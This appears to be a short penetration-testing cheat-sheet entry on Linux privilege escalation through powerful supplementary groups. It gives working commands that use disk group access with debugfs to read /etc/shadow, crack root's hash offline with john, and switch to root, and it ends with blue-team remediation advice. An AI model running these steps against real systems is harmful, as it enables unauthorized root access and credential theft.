# Supplementary-Group Abuse

Membership in a powerful group is root by another name — and `sudo -l` won't show it. Check
`id` the moment I land. 1 box.

```bash
id            # watch for: disk, docker, lxd, adm, shadow, video
```

## `disk` → raw filesystem read

The `disk` group allows reading the raw block device with `debugfs` to pull `/etc/shadow`
straight off it, bypassing file permissions — then crack root offline:

```bash
debugfs /dev/sda1
# debugfs:  cat /etc/shadow        → copy root's hash
john --wordlist=/usr/share/wordlists/rockyou.txt root.hash
su root
```

Other group → root paths worth knowing: `docker`/`lxd` (mount the host, container → host
root), `shadow` (read hashes), `adm` (read logs/secrets).

Full group-to-root reference:
[HackTricks — Interesting Groups (Linux PE)](https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/interesting-groups-linux-pe/index.html).

## Root cause & fix

A user placed in a group whose powers equal root (raw device, container control), usually
for convenience.

**Fix (blue team):** treat `disk`/`docker`/`lxd`/`shadow` membership as granting root —
don't assign it without need; audit group membership; use rootless/brokered container
access; strong `/etc/shadow` hashing.
